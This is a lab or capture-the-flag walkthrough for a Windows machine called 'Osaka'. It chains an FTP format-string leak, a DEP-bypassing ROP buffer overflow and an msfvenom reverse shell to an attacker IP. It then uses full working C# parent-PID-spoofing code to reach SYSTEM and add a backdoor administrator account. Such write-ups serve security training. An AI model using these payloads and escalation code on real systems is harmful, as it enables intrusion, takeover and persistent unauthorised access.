# Osaka - Writeup

## Overview

| Item       | Detail                          |
|------------|---------------------------------|
| Target     | 192.168.59.20 (Windows 10)      |
| Attacker   | 192.168.49.59 (Kali Linux)      |
| Difficulty | Hard                            |
| Techniques | Buffer Overflow, ROP Chain, Format String Leak, SeDebugPrivilege |

## Enumeration

### Port Scan

```bash
nmap -sC -sV 192.168.59.20
```

```
PORT     STATE SERVICE
21/tcp   open  ftp
135/tcp  open  msrpc
139/tcp  open  netbios-ssn
445/tcp  open  microsoft-ds
3389/tcp open  ms-wbt-server
5357/tcp open  wsdapi
```

### FTP Enumeration

A custom FTP server is running on port 21. Any credentials work for login.

```bash
ftp 192.168.59.20
# USER: admin / PASS: admin
```

The FTP root directory (`C:\dev`) contains the server binary `ftp.exe` and a `dev.txt` file. Download `ftp.exe` for local analysis.

```
ftp> binary
ftp> get ftp.exe
```

## Exploitation

### Step 1 - Format String Leak (ASLR Bypass)

Local analysis of `ftp.exe` reveals:

- **DEBUG command**: Vulnerable to format string attack → leaks memory addresses
- **RETR command**: Vulnerable to buffer overflow
- **DEP enabled**: Stack is non-executable, requires ROP chain

The `DEBUG` command echoes format specifiers without sanitization. By sending `%x|` tokens, we leak stack values including the binary's base address, defeating ASLR.

```python
payload = b"DEBUG " + b"%x|" * 100 + b"\r\n"
```

Response:
```
DEBUG ba10f0|1c46b8|1c4438|75ed52|...
```

The first leaked value is an address within the binary at offset `0x10F0`:
```
Binary base = 0xba10f0 - 0x10F0 = 0xba0000
```

### Step 2 - ROP Chain Construction (DEP Bypass)

With the base address known, we construct a ROP chain using gadgets from `ftp.exe` to call `VirtualAlloc` and allocate RWX memory for shellcode.

The ROP chain sets up the `VirtualAlloc` call frame via `PUSHAD`:

| Register | Value              | Purpose                     |
|----------|--------------------|-----------------------------|
| EBP      | POP EBP gadget     | Stack pivot placeholder     |
| EBX      | 0x1                | dwSize (rounds to page)     |
| EDX      | 0x1000             | flAllocationType (MEM_COMMIT) |
| ECX      | 0x40               | flProtect (PAGE_EXECUTE_READWRITE) |
| EDI      | RETN gadget        | ROP NOP                     |
| ESI      | JMP [EAX] gadget   | Redirect to VirtualAlloc    |
| EAX      | IAT &VirtualAlloc  | Function pointer            |

After `PUSHAD`, these values form a valid `VirtualAlloc` call on the stack. A `JMP ESP` gadget then redirects execution to the shellcode placed after the ROP chain.

### Step 3 - Buffer Overflow (RETR Command)

The `RETR` command overflows at **272 bytes** (268 + 4 bytes for saved EBP).

```
| Padding (272 bytes) | ROP Chain (64 bytes) | NOP Sled | Shellcode |
```

Generate shellcode:
```bash
msfvenom -a x86 --platform windows \
  -p windows/shell_reverse_tcp \
  LHOST=192.168.49.59 LPORT=443 \
  -f python -v sc
```

Start listener and send exploit:
```bash
nc -lvnp 443
python3 exploit.py
```

**Note**: The DEBUG command may crash the FTP server. The exploit reconnects automatically after the leak, waiting for the server to restart before sending the RETR payload.

### Initial Foothold

```
C:\dev> whoami
osaka\wilson
```

## Privilege Escalation

### Privilege Enumeration

```
C:\dev> whoami /priv

Privilege Name                  State
=============================== ========
SeLoadDriverPrivilege           Disabled
SeDebugPrivilege                Enabled
SeChangeNotifyPrivilege         Enabled
```

`SeDebugPrivilege` is enabled — this allows opening any process on the system regardless of its security descriptor.

### Parent PID Spoofing (SeDebugPrivilege Abuse)

`CreateProcessAsUser` fails here because Wilson lacks `SeAssignPrimaryTokenPrivilege`. The working technique is **Parent PID Spoofing**: create a new process with `winlogon.exe` (SYSTEM) as its parent, so the child inherits the SYSTEM token.

This uses `CreateProcessW` with `PROC_THREAD_ATTRIBUTE_PARENT_PROCESS` via an extended startup info structure.

```powershell
powershell -ep bypass
Get-Process winlogon   # Note the PID (e.g., 556)
```

Inline C# payload for parent PID spoofing:

```powershell
$code = @'
using System;
using System.Runtime.InteropServices;

public class PPS {
    [DllImport("kernel32.dll")]
    static extern IntPtr OpenProcess(uint access, bool inherit, int pid);

    [DllImport("kernel32.dll")]
    static extern bool InitializeProcThreadAttributeList(
        IntPtr lpAttrList, int count, int flags, ref IntPtr size);

    [DllImport("kernel32.dll")]
    static extern bool UpdateProcThreadAttribute(
        IntPtr lpAttrList, uint flags, IntPtr attr,
        ref IntPtr val, IntPtr cbSize, IntPtr prev, IntPtr retSize);

    [DllImport("kernel32.dll", CharSet=CharSet.Unicode)]
    static extern bool CreateProcessW(
        string app, string cmd, IntPtr pa, IntPtr ta,
        bool inherit, uint flags, IntPtr env, string dir,
        ref STARTUPINFOEX si, out PROCESS_INFORMATION pi);

    [StructLayout(LayoutKind.Sequential)]
    public struct STARTUPINFO {
        public int cb;
        public IntPtr lpReserved, lpDesktop, lpTitle;
        public int dwX, dwY, dwXSize, dwYSize,
                   dwXCountChars, dwYCountChars,
                   dwFillAttribute, dwFlags;
        public short wShowWindow, cbReserved2;
        public IntPtr lpReserved2, hStdInput, hStdOutput, hStdError;
    }

    [StructLayout(LayoutKind.Sequential)]
    public struct STARTUPINFOEX {
        public STARTUPINFO StartupInfo;
        public IntPtr lpAttributeList;
    }

    [StructLayout(LayoutKind.Sequential)]
    public struct PROCESS_INFORMATION {
        public IntPtr hProcess, hThread;
        public int pid, tid;
    }

    public static void Run(int parentPid, string cmd) {
        IntPtr hParent = OpenProcess(0x1F0FFF, false, parentPid);
        IntPtr size = IntPtr.Zero;
        InitializeProcThreadAttributeList(IntPtr.Zero, 1, 0, ref size);
        IntPtr attrList = Marshal.AllocHGlobal(size);
        InitializeProcThreadAttributeList(attrList, 1, 0, ref size);
        IntPtr parentHandle = hParent;
        UpdateProcThreadAttribute(attrList, 0, (IntPtr)0x00020000,
            ref parentHandle, (IntPtr)IntPtr.Size, IntPtr.Zero, IntPtr.Zero);
        STARTUPINFOEX si = new STARTUPINFOEX();
        si.StartupInfo.cb = Marshal.SizeOf(si);
        si.lpAttributeList = attrList;
        PROCESS_INFORMATION pi;
        CreateProcessW(null, cmd, IntPtr.Zero, IntPtr.Zero,
            false, 0x00080010, IntPtr.Zero, "C:\\", ref si, out pi);
    }
}
'@
Add-Type $code
```

Verify SYSTEM access:
```powershell
[PPS]::Run(556,"cmd.exe /c whoami > C:\Users\Public\test.txt")
type C:\Users\Public\test.txt
# nt authority\system
```

Create admin user:
```powershell
[PPS]::Run(556,"cmd.exe /c net user offsec Start123! /add")
[PPS]::Run(556,"cmd.exe /c net localgroup administrators offsec /add")
```

### Flag Retrieval

RDP in as the new admin user:
```bash
xfreerdp /u:offsec /p:Start123! /v:192.168.59.20
```

Read the flag from the Administrator desktop.

## Key Takeaways

1. **Format String + BOF combo**: The DEBUG command leaks addresses to defeat ASLR, enabling a reliable ROP chain for the RETR overflow.
2. **ROP over shellcode**: DEP prevents direct shellcode execution on the stack. The ROP chain calls `VirtualAlloc` to allocate executable memory first.
3. **CreateProcessAsUser vs Parent PID Spoofing**: `CreateProcessAsUser` requires `SeAssignPrimaryTokenPrivilege`. Parent PID spoofing only needs the ability to open the parent process (`SeDebugPrivilege`), making it the correct technique here.
4. **Server stability**: The FTP binary can crash from port scans or format string payloads. The exploit must handle reconnection gracefully.

## Tools Used

- nmap, ftp (enumeration)
- msfvenom (shellcode generation)
- Python3 + socket (custom exploit)
- PowerShell + inline C# (privilege escalation)
- xfreerdp (RDP access)
